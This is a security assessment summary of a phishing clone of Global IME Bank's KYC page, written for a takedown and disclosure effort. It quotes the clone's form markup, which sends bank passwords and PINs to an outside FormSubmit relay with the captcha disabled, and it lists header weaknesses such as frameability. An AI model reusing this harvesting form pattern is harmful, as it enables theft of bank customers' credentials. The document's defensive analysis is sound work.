# Global IME Bank clone

| | |
|---|---|
| **URL** | `https://globalimebank.vercel.app/` |
| **Impersonates** | Global IME Bank — KYC submission |
| **Assessed** | 26 November 2026 |
| **Result** | 1 critical, 1 high, 1 medium, 2 low, 2 info (7 findings) |

## What it was

A single hand-written HTML document (2,863 bytes) with an inline stylesheet and
**no JavaScript**. It used the bank's name and hotlinked the real logo from the
bank's CDN. The form asked for:

- first name, last name
- date of birth
- mobile number
- account password
- 4-digit transaction PIN

and posted everything to:

```html
<form action="https://formsubmit.co/[redacted-email]" method="POST">
  <input type="hidden" name="_subject" value="KYC Demo Submission">
  <input type="hidden" name="_captcha" value="false">
```

FormSubmit places the destination mailbox in the form action, so the
recipient's address was visible in the page source and in the browser's network
tab without any server-side access.

The email address is redacted in this public mirror. The private report keeps
it for the abuse submission.

## Why this one is the clearest

The Khalti and Laxmi findings involve APIs, authorization models, and storage
policies. This one needs none of that. A page collects a banking password and a
transaction PIN and mails them to a personal inbox. Findings 2–7 are supporting
detail; finding 1 is the whole story.

Supporting findings:

- password and PIN fields render in cleartext (no `type="password"`);
- no `X-Frame-Options` or CSP `frame-ancestors` — the page is frameable;
- wildcard CORS;
- missing CSP, `X-Content-Type-Options`, `Referrer-Policy`,
  `Permissions-Policy`;
- `_captcha=false` disables FormSubmit's anti-automation challenge;
- no server-side validation of the submitted values.

## Evidence

| Path | What it is |
|---|---|
| [`report.md`](report.md) | Full report, including the served markup and scope limits. |
| [`evidence/plaintext-password-pin.png`](evidence/plaintext-password-pin.png) | Rendered form showing the password and PIN fields in cleartext. |
| [`evidence/clickjacking-frame.png`](evidence/clickjacking-frame.png) | The target framed from a different origin. |

The screenshots use dummy values (`DummyPass123!` / `4711`). No submission was
made to the FormSubmit relay, so no mail was generated and nothing was planted
at the destination. That sink was outside the authorised scope.

The harness database (`project.db`) is not included: it contains raw request
history. The report keeps the test-case ledger and the evidence that matters.

## Status

The deployment, the relay, and the recipient address were included in the
takedown submissions. See [`docs/disclosure.md`](../../docs/disclosure.md).
